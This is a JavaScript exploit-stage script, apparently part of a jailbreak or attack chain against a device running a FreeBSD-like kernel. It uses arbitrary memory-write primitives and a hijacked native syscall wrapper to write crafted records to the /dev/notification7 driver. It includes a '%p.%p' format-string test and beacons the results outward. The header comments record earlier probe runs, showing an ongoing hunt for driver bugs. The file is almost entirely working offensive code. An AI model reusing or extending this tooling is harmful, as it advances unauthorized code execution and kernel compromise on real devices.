// probe522 — /dev/notification7 field/type matrix.
//
// probe521 result (runs 1519-1520): unit 0 drained (control), unit 6 retained
// (no consumer), unit 7 drained (live but silent consumer), unit 1 EACCES
// (0600). Unit 6 is closed; unit 1 is confirmed inaccessible. This probe maps
// the unit-7 consumer with benign 0xc30 records only:
//
//   R0 open U7
//   R1 type 0x65 baseline       body GALB-U7-T65
//   R2 type 0x64                body GALB-U7-T64
//   R3 type 0x00                body GALB-U7-T00
//   R4 type 0x66 (unknown)      body GALB-U7-T66
//   R5 type 0x65, target 0      body GALB-U7-TGT0
//   R6 type 0x65, flags 0       body GALB-U7-F0
//   R7 type 0x65, "%p.%p" body  body GALB-U7-FMT-%p.%p  (no %n)
//   R8 summary
//
// A drained record (read -1/EAGAIN 35) means the unit-7 consumer accepted it;
// a retained record (read 3120) means it did not drain that shape. No pointers,
// no kernel state change. Watch the console for any unit-7 debug/popup text.
const SYS = { open: 5, write: 4, read: 3, nanosleep: 240 };
const O_RDWR_NB = 6;
const TESTS = [
  { type: 0x65, target: 0xffffffff, flags: 1, body: 'GALB-U7-T65' },
  { type: 0x64, target: 0xffffffff, flags: 1, body: 'GALB-U7-T64' },
  { type: 0x00, target: 0xffffffff, flags: 1, body: 'GALB-U7-T00' },
  { type: 0x66, target: 0xffffffff, flags: 1, body: 'GALB-U7-T66' },
  { type: 0x65, target: 0x00000000, flags: 1, body: 'GALB-U7-TGT0' },
  { type: 0x65, target: 0xffffffff, flags: 0, body: 'GALB-U7-F0' },
  { type: 0x65, target: 0xffffffff, flags: 1, body: 'GALB-U7-FMT-%p.%p' }
];
let path = 0, rec = 0, rbuf = 0, ts = 0, fd = -2;
let res = [];
function putstr(addr, s, max) {
  for (let i = 0; i < max - 1 && i < s.length; i++) write8(addr + i, s.charCodeAt(i) & 0xff);
  write8(addr + Math.min(max - 1, s.length), 0);
}
function buildRec(t) {
  for (let i = 0; i < 0xc30; i++) write8(rec + i, 0);
  write32(rec + 0x00, t.type >>> 0);
  write32(rec + 0x10, t.target >>> 0);
  write32(rec + 0x2c, t.flags >>> 0);
  putstr(rec + 0x2d, t.body, 0x400);
  putstr(rec + 0x42d, 'cxml://psnotification/tex_icon_system', 0x803);
}
function poc_prepare() {
  const s = '/dev/notification7';
  path = malloc(32);
  for (let i = 0; i < s.length; i++) write8(path + i, s.charCodeAt(i));
  write8(path + s.length, 0);
  rec = malloc(0xc30);
  rbuf = malloc(0x2000);
  ts = malloc(16);
  write64(ts, 2n);       // tv_sec = 2
  write64(ts + 8, 0n);   // tv_nsec = 0
  globalThis.POC_ROUNDS = 9;
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) {
    return [
      { rax: SYS.open, address: t.syscall_wrapper, args: [path, O_RDWR_NB], tag: 'o' },
      { address: t.errno_fn, args: [], tag: 'oe' }];
  }
  if (R >= 1 && R <= TESTS.length) {
    if (fd < 0) return [{ address: t.errno_fn, args: [], tag: 'skip' }];
    buildRec(TESTS[R - 1]);
    return [
      { rax: SYS.write, address: t.syscall_wrapper, args: [fd, rec, 0xc30], tag: 'w' },
      { rax: SYS.nanosleep, address: t.syscall_wrapper, args: [ts, 0], tag: 's' },
      { rax: SYS.read, address: t.syscall_wrapper, args: [fd, rbuf, 0x2000], tag: 'r' },
      { address: t.errno_fn, args: [], tag: 're' }];
  }
  return [{ address: t.errno_fn, args: [], tag: 'sum' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const n = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  const errnoAt = (p) => { try { return read_uint32(read_memory(Number(BigInt.asUintN(64, p)), 4, 'e'), 0); } catch (x) { return -1; } };
  if (R === 0) {
    fd = n(v[1]);
    beacon('P522O7', `fd=${fd}|err=${errnoAt(v[2])}`);
    return false;
  }
  if (R >= 1 && R <= TESTS.length) {
    if (fd < 0) {
      res[R - 1] = `T${R}:open=${fd}|skip`;
      beacon('P522T' + R, res[R - 1]);
      return false;
    }
    const w = n(v[1]), rd = n(v[3]), re = errnoAt(v[4]);
    res[R - 1] = `T${R}:w=${w}|rd=${rd}|re=${re}`;
    beacon('P522T' + R, res[R - 1]);
    return false;
  }
  beacon('P522', res.join('|'));
  return false;
}
function poc_finish() {}
